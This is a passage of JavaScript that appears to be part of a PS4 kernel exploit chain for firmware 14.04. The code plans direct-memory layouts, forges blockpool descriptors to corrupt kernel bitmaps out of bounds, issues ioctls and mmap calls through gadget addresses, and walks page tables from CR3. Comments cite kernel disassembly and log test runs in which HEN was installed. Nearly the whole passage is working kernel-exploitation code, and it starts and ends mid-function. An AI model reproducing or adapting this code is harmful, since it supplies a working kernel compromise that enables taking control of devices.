      }
      // Pro fallback: if no k=1 gate block is free, try k=2..5 slabs
      // (k-1 dummy pools between A and V, kept open). Same q/bo/ORD0 rules,
      // same live jFree confirmation; only the gate translation changes.
      if (Z < 0) {
        for (var kF = 2; kF <= MAX_SLABS && Z < 0; kF++) {
          gateRunsK(kF);
          _fbSearch(0x41, 0x7F, "k" + kF + "-q0x41-0x7f", kF);
          if (Z < 0) {
            _fbSearch(0x01, 0x40, "k" + kF + "-q0x01-0x40", kF);
            if (Z < 0)
              _fbSearch(0x80, 0xFFF, "k" + kF + "-q0x80-0xfff", kF);
          }
        }
      }
      if (Z >= 0) {
        r.E_search.mode = "fallback-" + _fbMode;
        if (SLABS > 1) r.E_search.slabs = SLABS;
        CK("PLAN-FALLBACK", "q=" + h32(q) + " Z=" + h32(Z) + " ORD0="
           + h32(ORD0) + " Jgate=" + r.E_search.chosen.Jgate
           + " slabs=" + SLABS + " tier=" + _fbMode);
      }
    }
    PLANTRY.push({ nsweep: NSWEEP, spacing: h32(SPACING),
      spacing_mib: SPACING / 1048576, descstep: DESCSTEP,
      need: NEED, nord: NORD, ndesc: NDESC_PLAN, kmax: KMAX_FORGE,
      leaf: _ncnt(_leaf0), lvl1: _ncnt(_lv10), lvl2: _ncnt(_lv20),
      phys0: h32(PHYS0),
      band_mib: Math.floor(_physOf(0) / 1048576) + ".."
                + Math.floor(_physOf(NSWEEP - 1) / 1048576),
      span_mib: Math.floor((_physOf(NSWEEP - 1) - _physOf(0)) / 1048576),
      fits: Z >= 0 });
  }
  r.E_plan_tries = PLANTRY;
  // ---- WHY NO PLAN, IN TERMS OF THE DEVICE'S OWN MAP ------------------
  // The gate plants bit (Z+1)&63 of V's bitmap-A leaf q, and the block it
  // imports lives in qword 0x17BF+q. So a plan exists iff some q in
  // 1..0xFFF has >=12 free blocks in qword q (prime) AND a free block in
  // qword 0x17BF+q (gate). Report both sides when the exhaustive search
  // finds nothing: on a PS4 Pro with a starved low DMEM map the two sets can
  // be disjoint, in which case NO geometry exists for this boot and the
  // honest answer is a reboot (or closing the game), not a different offset.
  if (Z < 0) {
    var _pq = [], _gq = [], _served = [], _hit = [];
    for (var _ri = 0; _ri < RUNS.length; _ri++) {
      var _rl = RUNS[_ri].lo, _rh = RUNS[_ri].lo + RUNS[_ri].n - 1;
      for (var _qi = Math.floor(_rl / 64);
           _qi <= Math.floor(_rh / 64) && _qi <= 0xFFF; _qi++) {
        if (_qi < 1) continue;
        var _qb2 = _qi * 64;
        var _l2 = Math.max(_rl, _qb2), _h2 = Math.min(_rh, _qb2 + 63);
        if ((_h2 - _l2 + 1) >= 12 && _pq.indexOf(_qi) < 0) _pq.push(_qi);
      }
    }
    var _gr = gateRuns();
    for (var _gi = 0; _gi < _gr.length; _gi++) {
      var _gq0 = Math.floor(_gr[_gi].lo / 64);
      var _gq1 = Math.floor(_gr[_gi].hi / 64);
      for (var _g2 = _gq0; _g2 <= _gq1; _g2++)
        if (_gq.indexOf(_g2) < 0) _gq.push(_g2);
    }
    for (var _s = 0; _s < _gq.length; _s++) {
      var _qq = _gq[_s] - 0x17BF;
      if (_qq >= 1 && _qq <= 0xFFF && _served.indexOf(_qq) < 0) _served.push(_qq);
    }
    for (var _h = 0; _h < _pq.length; _h++)
      if (_served.indexOf(_pq[_h]) >= 0) _hit.push(_pq[_h]);
    var _fmtQ = function(a){
      if (!a.length) return "none";
      a.sort(function(x, y){ return x - y; });
      var out = [], s0 = a[0], pr = a[0];
      for (var i2 = 1; i2 < a.length; i2++) {
        if (a[i2] === pr + 1) { pr = a[i2]; continue; }
        out.push(s0 === pr ? h32(s0) : h32(s0) + ".." + h32(pr));
        s0 = pr = a[i2];
      }
      out.push(s0 === pr ? h32(s0) : h32(s0) + ".." + h32(pr));
      return out.slice(0, 12).join(",") + (out.length > 12 ? ",+" + (out.length - 12) : "");
    };
    r.E_plan_impossible = { prime_qwords: _fmtQ(_pq.slice()), gate_qwords: _fmtQ(_gq.slice()),
      gate_serves_prime_qwords: _fmtQ(_served.slice()), intersection: _fmtQ(_hit.slice()),
      note: "prime qword q needs >=12 free blocks, gate block is in qword 0x17BF+q; "
          + "no q satisfies both on this boot's DMEM map -- reboot or close the "
          + "running game/app to get a different map" };
    CK("PLAN-NONE", "prime qwords " + r.E_plan_impossible.prime_qwords
       + "; gate qwords " + r.E_plan_impossible.gate_qwords
       + " -> serve " + r.E_plan_impossible.gate_serves_prime_qwords
       + "; intersection " + r.E_plan_impossible.intersection
       + " -- no valid q on this DMEM map, reboot/close the game");

    // ---- PRO GEOMETRY DIAGNOSTIC (read-only; never arms a plan) --------
    // For prime leaf q and a free gate qword g, the OOB leaf lands correctly
    // only when A->V = 0x8208 + 8*(g-q). A blockpool object is 0x10480 bytes,
    // rounded to a 0x14000 KVA allocation; its base is 0x4000-page aligned.
    // This checks the actual distance demanded by this boot's map against
    // those allocator constraints, rather than trying an unsafe guessed idx.
    var _geom = { prime_qwords: _fmtQ(_pq.slice()), gate_qwords: _fmtQ(_gq.slice()),
      min_A_to_V: h32(0x14000), page_alignment: h32(0x4000),
      exact_page_aligned: [], supported_pool_strides: [], nearest: null };
    var _dMin = 0x7FFFFFFF, _dMax = 0, _nearErr = 0x7FFFFFFF;
    for (var _gqi = 0; _gqi < _gq.length; _gqi++) {
      for (var _pqi = 0; _pqi < _pq.length; _pqi++) {
        var _gval = _gq[_gqi], _pval = _pq[_pqi];
        var _needD = 0x8208 + 8 * (_gval - _pval);
        if (_needD < _dMin) _dMin = _needD;
        if (_needD > _dMax) _dMax = _needD;
        if (_needD >= 0x14000 && (_needD % 0x4000) === 0) {
          _geom.exact_page_aligned.push({ q: h32(_pval), gate_qword: h32(_gval),
            A_to_V: h32(_needD) });
          if ((_needD % 0x14000) === 0 && _needD <= 0x14000 * MAX_SLABS)
            _geom.supported_pool_strides.push({ q: h32(_pval), gate_qword: h32(_gval),
              slabs: _needD / 0x14000, A_to_V: h32(_needD) });
        }
        var _floorD = Math.floor(_needD / 0x4000) * 0x4000;
        var _ceilD = Math.ceil(_needD / 0x4000) * 0x4000;
        var _legalDs = [Math.max(0x14000, _floorD), Math.max(0x14000, _ceilD)];
        for (var _di = 0; _di < _legalDs.length; _di++) {
          var _errD = Math.abs(_legalDs[_di] - _needD);
          if (_errD < _nearErr) {
            _nearErr = _errD;
            _geom.nearest = { q: h32(_pval), gate_qword: h32(_gval),
              required_A_to_V: h32(_needD), nearest_page_aligned: h32(_legalDs[_di]),
              delta: h32(_errD) };
          }
        }
      }
    }
    _geom.required_A_to_V_range = _dMin === 0x7FFFFFFF ? null
      : [h32(_dMin), h32(_dMax)];
    _geom.has_page_aligned_geometry = _geom.exact_page_aligned.length > 0;
    _geom.has_current_pool_geometry = _geom.supported_pool_strides.length > 0;
    // Reference candidate from the 14.04 DMEM report. q=0x41 maps to the
    // 0x1040..0x107f free-map blocks, while gate qword 0x1800 maps to
    // 0x60000..0x6003f. This pair needs exactly one current pool stride;
    // report only whether the live free map supplies its required blocks.
    // This is read-only: it never releases or reallocates another process's
    // direct memory, and it does not arm a plan.
    var _refPrimeLo = 0x41 * 64, _refPrimeHi = _refPrimeLo + 64;
    var _refPrimeMax = 0;
    for (var _rpi = 0; _rpi < RUNS.length; _rpi++) {
      var _rplo = Math.max(_refPrimeLo, RUNS[_rpi].lo);
      var _rphi = Math.min(_refPrimeHi, RUNS[_rpi].lo + RUNS[_rpi].n);
      if (_rphi - _rplo > _refPrimeMax) _refPrimeMax = _rphi - _rplo;
    }
    var _refGateBits = [];
    for (var _rbit = 1; _rbit <= 53; _rbit++)
      if (gateFree(0x1800 * 64 + _rbit)) _refGateBits.push(_rbit);
    _geom.reference_candidate = {
      prime_qword: h32(0x41), prime_block_range: h32(_refPrimeLo) + ".." + h32(_refPrimeHi - 1),
      prime_max_consecutive_free: _refPrimeMax, prime_needed: 12,
      gate_qword: h32(0x1800), gate_free_bit_count: _refGateBits.length,
      gate_free_bits: _refGateBits.slice(0, 12), gate_bits_truncated: _refGateBits.length > 12,
      required_A_to_V: h32(0x8208 + 8 * (0x1800 - 0x41)),
      matches_current_pool_stride: (0x8208 + 8 * (0x1800 - 0x41)) === 0x14000,
      map_candidate: _refPrimeMax >= 12 && _refGateBits.length > 0
    };
    r.E_pro_geometry = _geom;
    CK("PRO-GEOMETRY", "required A->V="
       + (_geom.required_A_to_V_range ? _geom.required_A_to_V_range.join("..") : "none")
       + "; min=0x14000 page=0x4000; exact page-aligned="
       + _geom.exact_page_aligned.length + "; supported pool strides="
       + _geom.supported_pool_strides.length + "; nearest="
       + (_geom.nearest ? ("q=" + _geom.nearest.q + " gate=" + _geom.nearest.gate_qword
          + " need=" + _geom.nearest.required_A_to_V
          + " aligned=" + _geom.nearest.nearest_page_aligned
          + " delta=" + _geom.nearest.delta) : "none")
       + "; reference q=0x41/gate=0x1800 prime=" + _refPrimeMax + "/12"
       + " gate-bits=" + _refGateBits.length + " stride=0x14000"
       + " map-candidate=" + (_geom.reference_candidate.map_candidate ? "yes" : "no"));
  }
  // ---- and now confirm the winner LIVE, the same ioctl count the proven
  // fires already ran: the enumerated runs decided the search, the device
  // decides the plan.
  var liveOK = Z >= 0;
  if (liveOK) for (var fz = 0; fz < 12 && liveOK; fz++)
    if (!jFree(Z + fz)) liveOK = false;
  r.E_live_prime_free = liveOK;
  if (liveOK) for (var fo = 0; fo < NEED && liveOK; fo++)
    if (!jFree(ORD0 + fo)) liveOK = false;
  r.E_live_free_confirm = liveOK;
  if (!liveOK) { q = -1; Z = -1; ORD0 = -1; }
  var idxA = Z < 0 ? -1 : ((0x2800 * SLABS - 0x1041 + q) >>> 0);

  // ===== THE GATE BLOCK IS PART OF THE PLAN, NOT AN AFTERTHOUGHT ==========
  // Fire AD halted on f7_any_gate with every other assertion green. The gate
  // import needs ONE real block of its own, at
  //     Jg = idxA*64 + ((Z+1) & 63)   =   idxA*64 + bo + 1
  // and the live dmem query said 0x60483 is not free. Jg moves exactly one
  // block per bit offset, and bo is the one degree of freedom the search had
  // left unconstrained -- so it is made to answer to the DEVICE instead of to
  // the enumerated map. q is NOT varied: 0x41..0x7F is the whole derived
  // window and only q = 0x53 has free prime blocks this boot (q = 0x40 would
  // put idxA>>6 at 0x5F and move the gate's lvl1 write off A+0x10578).
  // Every alternative keeps f3_qword, f5_prime_hi and the no-overlap rule.
  r.E_gate_search = { base: null, n_tried: 0, tried: [], chosen: null };
  if (Z >= 0) {
    var Zbase = q * 64, boNow = Z - Zbase, okGate = false;
    r.E_gate_search.base = { q: h32(q), idxA: h32(idxA), bo: boNow,
      Jgate: h32((idxA * 64 + ((Z + 1) & 63)) >>> 0) };
    for (var gb = boNow; gb <= 52 && !okGate; gb++) {
      var zc2 = Zbase + gb;
      if ((zc2 + 11) > (Zbase + 63)) break;
      if (zc2 < R0) continue;
      if (((zc2 + 9) & 63) <= ((zc2 + 7) & 63)) continue;        // f5_prime_hi
      if (!((ORD0 + NEED) <= zc2 || ORD0 > (zc2 + 11))) continue; // no overlap
      if (!rFree(zc2, 12)) continue;
      var jg2 = (idxA * 64 + ((zc2 + 1) & 63)) >>> 0;
      if (SLABS > 1) {
        if (!gateFreeK(SLABS, jg2)) continue;
      } else if (r.E_search.mode) {
        if (!gateFree(jg2)) continue;
      } else if (GRUN !== null && (jg2 < GRUN.lo || jg2 > GRUN.hi)) continue;
      var gf2 = jFree(jg2);
      r.E_gate_search.n_tried++;
      if (r.E_gate_search.tried.length < 64)
        r.E_gate_search.tried.push({ bo: gb, Z: h32(zc2), Jgate: h32(jg2),
                                     free: gf2 });
      if (!gf2) continue;
      var pf2 = true;
      for (var fz2 = 0; fz2 < 12 && pf2; fz2++) if (!jFree(zc2 + fz2)) pf2 = false;
      if (!pf2) continue;
      Z = zc2; okGate = true;
      r.E_gate_search.chosen = { bo: gb, Z: h32(zc2), Jgate: h32(jg2),
        Hgate: hx(paOf(jg2).hi, paOf(jg2).lo),
        oob_bit: (zc2 + 1) & 63, prime_bit: (zc2 + 9) & 63,
        moved_by: gb - boNow };
    }
    if (!okGate) {
      r.E_gate_search.verdict = "no bit offset in leaf qword " + h32(q)
        + " has BOTH 12 free prime blocks and a free gate block; this boot's "
        + "DMEM map cannot arm the gate -- reboot needed";
      q = -1; Z = -1; ORD0 = -1; idxA = -1;
    }
  }

  // the triple probe descriptor
  var IDX_W = 0x17BB, BIT_W = 0x3F;
  var ST_LIVE = 0x10000000;   // 82628850's mandatory block-state field
  var DESC_W = (ST_LIVE | (IDX_W << 6) | BIT_W) >>> 0;    // 0x1005EEFF

  var PR = [];
  if (Z >= 0) for (var pi0 = 0; pi0 < NP; pi0++) {
    var kb = Z + pi0 * 3, m1 = kb + 1;
    var Jg = (idxA * 64 + (m1 & 63)) >>> 0, b0 = ORD0 + pi0 * NORD;
    var ex = [];
    for (var xk = 0; xk < 8; xk++) ex.push(h32((0x1F000000 | (b0 + xk)) >>> 0));
    PR.push({ pair: pi0 + 1, close_order: (pi0 % 2 === 0) ? "forward" : "reverse",
      Apager: h32(kb), M1: h32(m1), M1bit: h32(m1 & 63),
      Vprime: h32(Z + 9 + pi0), Vprimebit: h32((Z + 9 + pi0) & 63),
      Vord: h32(b0) + ".." + h32(b0 + NORD - 1),
      Jw: h32(b0 + NORD), _Jw: b0 + NORD,
      Jgate: h32(Jg), Hgate: hx(paOf(Jg).hi, paOf(Jg).lo),
      _Jgate: Jg, _kb: kb, _Vprime: Z + 9 + pi0, _b0: b0, expect_array: ex,
      Hgate_free: jFree(Jg) });
  }
  var gFree = 0;
  for (var uj = 0; uj < PR.length; uj++) if (PR[uj].Hgate_free) gFree++;

  // DERIVED, NOT HARDCODED: W's VA reservation must cover the sweep's len.
  // Fire AA died exactly here. mp(Wfd, 0x1000000) was written when NSWEEP was
  // 256; the adaptive loop then chose 512, so 82629CF0's gate
  //     *(_QWORD *)(entry + 40) - va >= len        (vm_map_entry.end, +40)
  // failed and the syscall returned the PRESET v2 = 22 without ever calling
  // 82629EB0 -- which is why no ENOMEM/EINVAL immediate exists in that subtree.
  // ⭐ Fire AJ: the 654 can be re-issued as often as we like (8262A4B0
  // unmaps nothing, 82628580 only borrows and returns an 8 KiB bplbuf), so
  // the ONLY finite resource in a re-aim round is VA inside W's single mmap.
  // Reserve the sweep plus a re-aim budget up front; the 654 gate is
  // entry->end - va >= len, which is exactly what killed Fire AA.
  // ⛔ Fire AK run 1 halted here: REAIM_BLOCKS 2048 asked blockpool mmap
  // for 0x8400000 (132 MiB) and it answered ENOMEM, while Fire AJ's
  // 0x5000000 (80 MiB) succeeded. The ceiling is a property of the pool, not
  // a constant I get to pick -- so TRY a ladder and keep the largest length
  // the device actually grants. A failed mmap costs no DMEM, so the ladder is
  // free; a hardcoded length is not. (Same lesson as Fire AA's EINVAL.)
  var WMAP_TRY = [(NSWEEP + 1216) * 0x10000,
                  (NSWEEP +  512) * 0x10000,
                  (NSWEEP +  128) * 0x10000,
                  (NSWEEP +   16) * 0x10000,
                   NSWEEP         * 0x10000];
  var WMAPLEN = WMAP_TRY[0];                     // revised at mmap time

  r.E_plan = {
    free_runs: runs, R0: h32(R0), run_blocks: RN,
    q: Z < 0 ? null : h32(q), Z: Z < 0 ? null : h32(Z),
    idxA: Z < 0 ? null : h32(idxA), slabs: SLABS,
    q_window: h32(Q_LO) + ".." + h32(Q_HI) + " (derived: idxA>>6 == 0x60 keeps "
              + "the gate's lvl1 at A+0x10578, and q>>6 == 1 keeps V's bitmap-A "
              + "lvl1 at qword 0x1001 bit 1 -- both as in every proven fire)"
              + (r.E_search.mode ? ("; chosen via " + r.E_search.mode
                 + (SLABS > 1 ? (" with V at A+" + SLABS + "*0x14000") : "")) : ""),
    search: r.E_search, live_free_confirmed: r.E_live_free_confirm,
    NEED_blocks: NEED,
    ORD0: Z < 0 ? null : h32(ORD0),
    gate_lands: Z < 0 ? null : ("A+0x" + (0x8278 + idxA*8).toString(16)
              + " -> V+0x" + (0x8278 + idxA*8 - SLABS*0x14000).toString(16)
              + "  (want 0x" + (0x70 + q*8).toString(16) + ")"),
    triple: { desc: h32(DESC_W), idx: h32(IDX_W), bit: h32(BIT_W),
      lands: "V+0x" + (0x8278 + IDX_W*8).toString(16)
           + " == (V+0x14000)+0x" + (0x8278 + IDX_W*8 - 0x14000).toString(16)
           + " = W+0x50, bit 63 = bit 31 of W's activeB",
      bit23_clear: (DESC_W & 0x800000) === 0,
      idx_fits_16bit: ((DESC_W >>> 6) & 0xFFFF) === IDX_W,
      destructor_ignores_activeB: "82627dea reads only pool+0x48 and pool+0x4C" },
    pairs: PR, gates_free: gFree + "/" + NP,
    f1_window:      Z >= 0,
    f2_island:      Z >= 0 && q >= 1 && q <= 0xFFF
                    && SLABS >= 1 && SLABS <= MAX_SLABS
                    && idxA >= 0x17C0 && idxA < 0x40000
                    && (0x70 + q * 8 + 8) <= 0x8070,
    f2_gate_lvl1_path: Z >= 0
                    && (0x8278 + (0x1000 + (idxA >>> 6)) * 8) >= 0x10480
                    && (0x8278 + (0x1000 + (idxA >>> 6)) * 8) < 0x14000
                    && (idxA >>> 12) < 64
                    && (0x8278 + 0x1040 * 8) < 0x10480,
    f2_vtree_path:  Z >= 0 && q >= 1 && q <= 0xFFF
                    && (0x1000 + (q >>> 6)) <= 0x103F
                    && (q >>> 6) < 64,
    f2_proven_path: Z >= 0 && (idxA >>> 6) === 0x60 && (q >>> 6) === 1,
    f2_path_detail: Z < 0 ? null
      : ("gate lvl1 -> A+0x" + (0x8278 + (0x1000 + (idxA >>> 6)) * 8).toString(16)
         + ", gate lvl2 -> A+0x" + (0x8278 + 0x1040 * 8).toString(16)
         + ", V bitmap-A lvl1 qword 0x" + (0x1000 + (q >>> 6)).toString(16)
         + " bit " + (q & 63)),
    f3_qword:       Z >= 0 && ((Z + 11) >>> 6) === q,
    f4_above_run:   Z >= 0 && Z >= R0,
    f5_prime_hi:    Z >= 0 && ((Z + 9) & 63) > ((Z + 7) & 63),
    f6_gate_lands:  Z >= 0 && (0x8278 + idxA*8 - SLABS*0x14000) === (0x70 + q*8),
    f7_any_gate:    gFree > 0,
    // the old f13 demanded forged k < W's real leaf qword. W now holds no real
    // free bit at all, so the bound is purely W's object, checked three ways.
    f13_leaf_in_obj:  (0x8278 + KMAX_FORGE * 8) < 0x10480,
    f13_lvl1_in_obj:  (0x10278 + (KMAX_FORGE >>> 6) * 8) < 0x10480,
    f13_lvl2_bit_ok:  (KMAX_FORGE >>> 6) <= 63,
    f13_detail:       "forged k 0x0.." + h32(KMAX_FORGE)
                      + "; leaf write W+0x" + (0x8278 + KMAX_FORGE * 8).toString(16)
                      + ", lvl1 W+0x" + (0x10278 + (KMAX_FORGE >>> 6) * 8).toString(16)
                      + ", lvl2 bit " + (KMAX_FORGE >>> 6)
                      + " -- all must stay inside W's 0x10480 object",
    f13_kmax:         true,
    f16_freeB_pow2:   FB_LOG2 >= 0,
    f16_freeB_desc:   DESC_FB !== 0 && (DESC_FB & 0x800000) === 0
                      && ((DESC_FB >>> 6) & 0xFFFF) === IDX_FB
                      && (DESC_FB & 0x30000000) === 0x10000000,
    f16_freeB_lands:  (0x8278 + IDX_FB * 8 - 0x14000) === 0x48,
    f16_detail:       "desc " + h32(DESC_FB) + " -> idx " + h32(IDX_FB)
                      + " -> W+0x48 bit " + (32 + FB_LOG2)
                      + " = freeB bit " + FB_LOG2 + " => freeB = " + NSWEEP,
    f14_desc_fits:  NORD >= NDESC_PLAN,
    f15_sweep_fits: WMAPLEN >= NSWEEP * 0x10000,
    f15_vmap_fits:  (NORD * 0x10000) <= BIGVA,
    f15_detail:     "W mmap len 0x" + WMAPLEN.toString(16)
                    + " must cover sweep len 0x" + (NSWEEP * 0x10000).toString(16)
                    + "; V's 654 len 0x" + (NORD * 0x10000).toString(16)
                    + " must fit BIG 0x" + BIGVA.toString(16),
    f8_triple_math: (0x8278 + IDX_W*8 - 0x14000) === 0x50,
    f9_triple_desc: ((DESC_W >>> 6) & 0xFFFF) === IDX_W && (DESC_W & 63) === BIT_W
                    && (DESC_W & 0x800000) === 0,
    f11_state_live: (DESC_W & 0x30000000) === 0x10000000,
    f12_state_not_panic: (DESC_W & 0x30000000) !== 0x20000000
                      && (DESC_W & 0x30000000) !== 0x30000000,
    f10_prop_safe:  (0x8278 + 0x1040*8) < 0x10480
  };
  var okA = r.E_plan.f1_window && r.E_plan.f2_island && r.E_plan.f3_qword
         && r.E_plan.f2_gate_lvl1_path && r.E_plan.f2_vtree_path
         && r.E_plan.f4_above_run && r.E_plan.f5_prime_hi && r.E_plan.f6_gate_lands
         && r.E_plan.f7_any_gate && r.E_plan.f8_triple_math && r.E_plan.f9_triple_desc
         && r.E_plan.f13_leaf_in_obj && r.E_plan.f13_lvl1_in_obj
         && r.E_plan.f13_lvl2_bit_ok
         && r.E_plan.f14_desc_fits && r.E_plan.f15_sweep_fits
         && r.E_plan.f15_vmap_fits
         && r.E_plan.f16_freeB_pow2 && r.E_plan.f16_freeB_desc
         && r.E_plan.f16_freeB_lands
         && r.E_plan.f11_state_live && r.E_plan.f12_state_not_panic
         && r.E_plan.f10_prop_safe;
  r.E_all_assertions = okA;
  if (!okA) { CK("HALT", "assertion failed, nothing fired, R0=" + h32(R0));
    callAddr(WANT[6].addr, dfd);
    r.HALTED = r.E_plan_impossible
      ? ("no valid DMEM plan on this map (prime and gate regions do not overlap)"
         + (_proDmemDeclined
            ? "; Pro DMEM test was declined -- run again and accept the dialog, or reboot/close the game"
            : "; run again and accept the Pro DMEM test dialog, or reboot/close the game"))
      : "assertion failed -- NOTHING fired, no pool opened"; return r; }
  CK("PLAN-OK", "q=" + h32(q) + " Z=" + h32(Z) + " idxA=" + h32(idxA)
     + " ORD0=" + h32(ORD0) + " gates " + gFree + "/" + NP
     + (SLABS > 1 ? (" slabs=" + SLABS) : ""));

  // ========================== helpers ================================
  var CNT = alloc(0x20);
  function cnt(fd){
    CNT.u8.fill(0xAA);
    var rc = callAddr(WANT[54].addr, fd, 0x4010A802, CNT.addr).i32|0;
    if (rc !== 0) return "ERR rc="+rc+" errno="+E();
    return [CNT.dv.getUint32(0x00,true)>>>0, CNT.dv.getUint32(0x04,true)>>>0,
            CNT.dv.getUint32(0x08,true)>>>0, CNT.dv.getUint32(0x0c,true)>>>0]
           .map(h32).join(",");
  }
  var REC = alloc(0x40);
  function imp(fd, blk, nb){
    var qa = paOf(blk), bytes = (nb * 0x10000) >>> 0;
    var uLo = (qa.lo + bytes) >>> 0, uHi = (uLo < qa.lo) ? (qa.hi + 1) >>> 0 : qa.hi;
    REC.u8.fill(0);
    REC.dv.setUint32(0x00, bytes, true); REC.dv.setUint32(0x04, 0, true);
    REC.dv.setUint32(0x08, qa.lo, true); REC.dv.setUint32(0x0c, qa.hi, true);
    REC.dv.setUint32(0x10, uLo, true);   REC.dv.setUint32(0x14, uHi, true);
    REC.dv.setUint32(0x18, 0, true);     REC.dv.setUint32(0x1c, 0, true);
    var rc = callAddr(WANT[54].addr, fd, 0xC020A801, REC.addr).i32|0;
    return { rc: rc, errno: rc ? E() : 0, req: hx(qa.hi, qa.lo),
             got: hx(REC.dv.getUint32(0x0c,true), REC.dv.getUint32(0x08,true)) };
  }
  // BIG is V's blockpool VA reservation and 654 cannot map past it.
  // Fire V's first run died exactly here: NORD 72 asks for 0x480000 while
  // BIG was 0x400000, so the 654 returned -1 with freeB still 0x48.
  var BIG = BIGVA, PROT = 0x33, SHR = 1;      // covers NORD and NSWEEP
  function mp(fd, len){
    var m = callAddr(WANT[477].addr, 0, len, PROT, SHR, fd, 0);
    if ((m.lo|0) === -1) return { ok:false, errno:E() };
    return { ok:true, va:new int64(m.lo, m.hi), raw:hx(m.hi, m.lo) };
  }
  // A 128 MiB reservation is a CONSTANT, and fire AT died on it: A's import
  // returned 0 and its mmap answered errno 12. W already walks a ladder for
  // this; A and V get the same one. Rung 0 is the proven 0x8000000, so a
  // process with the hole left behaves exactly as every earlier fire did.
  var BIG_TRY = [0x8000000, 0x6000000, 0x5000000, 0x4000000,
                 0x3000000, 0x2000000, 0x1800000, 0x1400000,
                 0x1000000, 0x800000, 0x400000, 0x200000, 0x100000];
  // A's ladder runs the other way: smallest first, so it leaves the big
  // hole behind for V. Rung 0 is 0x200000 == 16x A's largest use (0x20000).
  var SMALL_TRY = [0x200000, 0x400000, 0x800000, 0x1000000, 0x2000000];
  function mpS(fd, tag){
    var out = { ladder: [], ok: false, floor: "0x20000" };
    for (var si = 0; si < SMALL_TRY.length; si++) {
      var sn = SMALL_TRY[si], t = mp(fd, sn);
      out.ladder.push(h32(sn) + (t.ok ? ":ok" : (":errno" + t.errno)));
      if (t.ok) { out.ok = true; out.va = t.va; out.raw = t.raw;
                  out.len = sn; break; }
    }
    if (!out.ok) out.errno = E();
    CK("MMAP-SMALL", tag + " ascending  " + out.ladder.join(" ")
       + (out.ok ? ("  => len " + h32(out.len) + " at " + out.raw)
                 : "  => ALL RUNGS REFUSED"));
    return out;
  }
  function mpL(fd, floor, tag){
    var out = { ladder: [], floor: h32(floor), ok: false };
    // ASCENDING, not descending. V's 654 maps exactly NORD * 0x10000 and a
    // larger reservation buys it nothing, while W's re-aim budget IS its
    // reservation length -- so V takes the smallest rung that clears its
    // floor and leaves the rest of the address space to W.
    for (var li = BIG_TRY.length - 1; li >= 0; li--) {
      var ln = BIG_TRY[li];
      if (ln < floor) continue;
      var t = mp(fd, ln);
      out.ladder.push(h32(ln) + (t.ok ? ":ok" : (":errno" + t.errno)));
      if (t.ok) { out.ok = true; out.va = t.va; out.raw = t.raw;
                  out.len = ln; break; }
    }
    if (!out.ok) out.errno = E();
    CK("MMAP-LADDER", tag + " floor " + out.floor + "  "
       + out.ladder.join(" ") + (out.ok ? ("  => len " + h32(out.len)
       + " at " + out.raw) : "  => ALL RUNGS REFUSED"));
    return out;
  }
  function dws(va, n){
    var o = [];
    for (var dd = 0; dd < n; dd++) o.push(h32(p.read4(va.add32(dd*4))));
    return o;
  }
  function sum0(cs){ var z = ("" + cs).split(",");
    return z.length === 4 && ((parseInt(z[0],16)|0) + (parseInt(z[1],16)|0)) === 0; }

  var pools = [], keep = [], out = {}, srLeft = [];
  function srNote(f){ if (srLeft.indexOf(f) < 0) srLeft.push(f); }
  // ============ SR -- SAFE RELEASE OF THE POOLS LEFT OPEN ============
  // sub_FFFFFFFF82627DA0 (vm_blockpool.c:546) is the pool destructor. The
  // fileops close 8262CF30 reaches it through fdrop when the last reference
  // goes, which at process death is fdescfree:
  //     8262cf37  mov rdi,[rax]          ; fp->f_data = the pool
  //     8262cf3a  mov qword [rax],0
  //     8262cf46  lock xadd [rdi+58h],eax ; eax = -1
  //     8262cf4b  cmp eax,1
  //     8262cf50  call 82627DA0
  // and the destructor's first act, after ORing bitmap B (pool+0x8278) into
  // bitmap A (pool+0x70), is this branch:
  //     82627de6  mov  eax,[r13+4Ch]     ; freeB
  //     82627dea  add  eax,[r13+48h]     ; + freeA
  //     82627dee  test eax,eax
  //     82627df0  jle  82627F23          ; -> straight to the unlink
  // Taking that jle skips the ENTIRE release walk. Not taking it makes the
  // destructor tzcnt down the bitmap and call 82478320 once per block, with
  // pool+0x38 as the base -- and V's freeB is a forged 0x364 with no real
  // blocks behind it while W's base carries our 48-bit wrap, so those calls
  // answer 2 and 823107F0 panics "failed to free DMEM: %d".
  //
  // MEASURED ON HARDWARE 2026-12-05: HEN installed, wrote /data/hen, ran
  // every patch, notified "Welcome to HEN 2.2.0 BETA", then restarted
  // SceShellUI. The WebProcess died, fdescfree ran this destructor, and the
  // console printed "anic: failed to free DMEM: 2" and rebooted. The HEN run
  // was clean; the EXIT was not. This is the 14.04 counterpart of 14.02's
  // step 12, which pinned inm_refcount so inm_release could never take its
  // free branch -- same shape: neutralise the lethal branch, close nothing.
  //
  // The object is identified by IDENTITY, not by shape: the four counters
  // read through the physical window must be byte-equal to the four the
  // kernel's own 0x4010A802 arm copies out for that same fd.
  var sr = { ran: false, recs: [], done: {}, VERDICT: "NOT-RUN", SAFE: false };
  var srEV = null;
  var srEvict = function () {
    if (!srEV) srEV = alloc(8 * 1024 * 1024);
    var u8 = srEV.u8, acc = 0;
    for (var q1 = 0; q1 < u8.length; q1 += 64) acc += u8[q1];
    for (var q2 = 0; q2 < u8.length; q2 += 64) u8[q2] = 1;
    return acc;
  };
  // ---- KVA -> physical ---------------------------------------------
  // The pool object is malloc(66688) (82628050 step: 0x10480 bytes, which is
  // also why bitmap B ends exactly at the object's last byte). 66688 is far
  // above UMA's largest zone, so malloc takes the kmem_malloc path and hands
  // back KVA, not direct-map memory. MEASURED fire BD: f_data for fd52 and
  // fd51 read 0xffffff800bde4000 and 0xffffff800bdd0000 while every small
  // object we touch -- proc, ucred, filedesc, struct file, fd_ofiles -- is
  // 0xffffe9e8......... So a DMAP subtraction is wrong here and a page-table
  // walk is required.
  // pmap_activate (82262C40) is  mov rcx,[rax+200h] ; mov cr3,rcx , so the
  // qword at p_vmspace+0x200 is loaded straight into CR3 and IS the physical
  // address of our PML4; pmap_pinit copies the kernel's upper half into every
  // user pmap, so our own PML4 resolves kernel VAs.
  var srCR3 = -1;
  function srIdx(hi, lo, sh) {
    if (sh >= 32) return (hi >>> (sh - 32)) & 0x1ff;
    return (((lo >>> sh) | (hi << (32 - sh))) >>> 0) & 0x1ff;
  }
  function srWalk(MAPPf, QWf, hi, lo, tag) {
    var o = { path: [] };
    if (srCR3 < 0) { o.err = "CR3 was never derived"; return o; }
    var tbl = srCR3, SH = [39, 30, 21, 12];
    for (var L = 0; L < 4; L++) {
      var idx = srIdx(hi, lo, SH[L]);
      var mm = MAPPf(tbl + idx * 8, tag + "t" + L);
